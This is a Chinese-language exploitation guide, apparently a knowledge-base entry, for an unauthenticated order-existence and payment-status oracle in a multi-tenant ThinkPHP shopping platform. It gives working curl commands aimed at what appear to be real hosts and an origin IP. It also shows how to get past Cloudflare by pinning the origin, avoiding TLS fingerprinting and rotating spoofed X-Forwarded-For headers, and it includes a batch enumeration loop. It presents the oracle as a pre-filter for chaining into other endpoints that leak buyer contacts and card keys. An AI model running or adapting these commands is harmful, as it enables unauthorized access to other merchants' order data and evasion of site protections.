# 鲸商城PRO /index.php/payApi/Pay/query 未授权订单存在性 + 支付状态 oracle

## 0. 结论

支付侧接口 `POST /index.php/payApi/Pay/query` 只接收 `trade_no` 一个字段：

- 完全匿名可打（无 Cookie、无 Merchant-Token、无 ticket、无人机验证）；
- 不校验登录态，**也不校验订单归属**（对他人买家、他人店铺的单号同样返回结果）；
- 响应按单号是否存在二分，且 `data.status` 直接暴露支付状态。

即：**跨租户订单存在性 + 支付状态预言机**。

| 输入 | HTTP | 长度 | 响应 | 判读 |
|---|---|---|---|---|
| 真实存在的单号（他人店铺） | 200 | ~64B | `{"code":1,"msg":"success","time":<epoch>,"data":{"status":1}}` | 单号存在，status 即支付状态 |
| 格式合法但不存在的单号 | 200 | ~64B | `{"code":0,"msg":"订单不存在","time":<epoch>,"data":null}` | 单号无效（阴性对照） |
| 带有效 Merchant-Token 投同一已知单 | 200 | ~64B | 与匿名完全一致 `{"code":1,"data":{"status":1}}` | 鉴权与归属均未校验 |

`trade_no` 格式：`JR` + `YYMMDD` + 6 位字母数字（如 `JR261109UM1ZU4`）。

## 1. 前置条件

- 目标为鲸商城PRO / 同类 ThinkPHP8 多租户商城，`/index.php/` 前缀下 `payApi` 命名空间可达；
- 零凭据（Cookie / Merchant-Token / ticket 都不需要）；
- 手上有一个真实存在的 trade_no：来源为订单泄露、商户台账，或同产品未授权检索 `/shopApi/Order/list`（kb 631）。随机猜号段命中率极低；
- 目标在 Cloudflare/CDN 后：
  - `curl` 必须 `--noproxy '*'`（平台代理出口会吃 Managed Challenge / 造出假 200）；
  - 用 `--resolve <HOST>:443:<ORIGIN_IP>` 钉源站最稳；
  - 不要用 Python `urllib`/`requests` 直打，TLS 指纹会被 CF 403（脚本里改 `subprocess` 调 curl）；
  - 串行请求间隔 ≥ 3.5s，否则 CF 1015 / 429；
- **关键参数**：直连源站时若回 404 / 空体，需要补 `X-Forwarded-Host: <该站前端品牌域>`（从首页 HTML / 前端 config 里取），否则路由不进业务站点；实测有效。

## 2. 最小手工复现

```bash
HOST=f.sdyck.com              # 换目标域
IP=16.162.16.241              # 源站 IP
FRONT=ysfaka.cc               # 该站前端品牌域（X-Forwarded-Host）
BASE="https://$HOST/index.php/payApi/Pay/query"

# ① 阳性：一个真实存在的、属于他人店铺的单号
curl -s -k --noproxy '*' --resolve "$HOST:443:$IP" \
  -H "X-Forwarded-Host: $FRONT" -H "X-Forwarded-For: 203.0.113.77" \
  -H 'Content-Type: application/json' \
  -o /tmp/p1 -w '[%{http_code} %{size_download}]\n' \
  -X POST "$BASE" -d '{"trade_no":"JR261109UM1ZU4"}'
cat /tmp/p1
# => [200 64]
#    {"code":1,"msg":"success","time":1794651835,"data":{"status":1}}

# ② 阴性对照：格式合法但不存在
curl -s -k --noproxy '*' --resolve "$HOST:443:$IP" \
  -H "X-Forwarded-Host: $FRONT" \
  -H 'Content-Type: application/json' \
  -o /tmp/p2 -w '[%{http_code} %{size_download}]\n' \
  -X POST "$BASE" -d '{"trade_no":"JR261115ZZZZZZ"}'
cat /tmp/p2
# => [200 64]
#    {"code":0,"msg":"订单不存在","time":179465... ,"data":null}
```

两条长度相同但 `code`/`msg` 明确分叉，说明服务端确实落到订单表按单号查询，不是统一拦截页。

## 3. 归属校验对照（抬升结论：不是"公开数据"，是"没校验"）

用任意有效商户的 `Merchant-Token`（`uid=73` 一类）投**同一个已知单号**：

```bash
curl -s -k --noproxy '*' --resolve "$HOST:443:$IP" \
  -H "X-Forwarded-Host: $FRONT" \
  -H "Merchant-Token: <REDACTED>" \
  -H 'Content-Type: application/json' \
  -o /tmp/p3 -w '[%{http_code} %{size_download}]\n' \
  -X POST "$BASE" -d '{"trade_no":"JR261109UM1ZU4"}'
cat /tmp/p3     # => [200 64] {"code":1,"msg":"success","data":{"status":1}}
```

匿名与带 token 结果**完全一致** ⇒ 该接口没有做「订单是否属于当前商户」的归属校验，也没有做登录门槛。

## 4. 与 `shopApi/Pay/query` 的行为差异（排除网关伪造）

对同一个 trade_no：

| 路径 | 响应 |
|---|---|
| `POST /index.php/payApi/Pay/query` | 200 / 64B `{"code":1,"data":{"status":1}}` |
| `POST /index.php/shopApi/Pay/query` | 200 / 67B 「超时无法查询」 |
| `shopApi/Pay/query` + 非法单号 | 500 通用异常页 |

两个命名空间行为不同 ⇒ 本接口是真实业务分支，不是统一网关的固定返回。

## 5. 批量用法

```bash
while read -r NO; do
  curl -s -k --noproxy '*' --resolve "$HOST:443:$IP" \
    -H "X-Forwarded-Host: $FRONT" -H "X-Forwarded-For: $RANDOM.$RANDOM.1.1" \
    -H 'Content-Type: application/json' \
    -o /tmp/o -w '%{http_code} ' \
    -X POST "$BASE" -d "{\"trade_no\":\"$NO\"}"
  echo "$NO $(head -c 160 /tmp/o)"
  sleep 3.5
done < trade_nos.txt
```

输出解释：

- `code:1` → 单号存在，`data.status` 记录支付状态；
- `code:0` + 「订单不存在」→ 单号无效（可从候选表剔除）。

单号来源：先走 `/shopApi/Order/list`（kb 631，自动化解图形验证码 + 无归属 ticket）或公开渠道拿一批候选，再用本接口做有效性/支付状态预筛。

## 6. 判据速查

| 观察 | 判读 |
|---|---|
| 200 + `{"code":1,"data":{"status":<n>}}` | 单号存在，n = 支付状态 |
| 200 + `{"code":0,"msg":"订单不存在"}` | 单号不存在（阴性对照有效） |
| 两者同时出现且长度稳定 | 存在性 + 状态 oracle 成立 |
| 所有单号都 `code:0` | 先确认阳性样本；可能只是号段没命中，不能据此否定 |
| 所有单号都 `code:1` 且 status 恒定 | 疑似前置页/统一返回伪造，加 `--resolve` 直连源站重测 |
| 404 / 空体 | 缺 `/index.php/` 前缀，或缺 `X-Forwarded-Host` |
| 403 + `cf-mitigated: challenge` | 走了代理或 Python TLS 指纹，改 `curl --noproxy '*'` + `--resolve` |
| 429 / `error code: 1015` | 请求太快，降到 ≥3.5s/发 |

## 7. 影响与定级

- 匿名即可判定任意 `trade_no` **是否真实存在、是否已支付**，无任何鉴权/归属/人机门槛；
- 响应不含 contact、金额、卡密等 PII，信息面局限于"订单状态"，故定 **low**；
- 价值在**预筛**：与同产品 `/shopApi/Order/list`（未授权全站订单检索）、`/shopApi/Order/info`（回吐买家 contact）、`/shopApi/Order/exportCards`（导出卡密）组合后，可先筛出"存在且已支付"的单再打下游，显著降低无谓请求与 CF 触发；
- 同产品买家端同类 oracle 见 kb 1365（`/shopApi/Order/checkNeedComplaintPwd`，泄露"是否已有投诉"），两者互补：一个查支付态，一个查售后态。

## 8. 常见失败原因

1. **走了代理 / 用了 Python requests**：403 Managed Challenge 或代理页假 200。改 `curl -k --noproxy '*' --resolve`。
2. **少了 `/index.php/` 前缀**：返回 ThinkPHP 404 页（约 2308B「File Not Found」）。
3. **没带 `X-Forwarded-Host`**：直连源站时被路由到默认站点，返回 404 / 空体 / 非业务页。该头填站点自身的前端品牌域（首页资源与 config 里能取）。
4. **拿不到阳性样本**：随机号段不会命中（含日期 + 随机段），必须先有真实 trade_no。
5. **请求过快**：CF 1015 / 429，串行放慢并逐发随机 `X-Forwarded-For`。
6. **误把 `shopApi/Pay/query` 当本接口**：它的回显是「超时无法查询」/500，不是 `code:1`。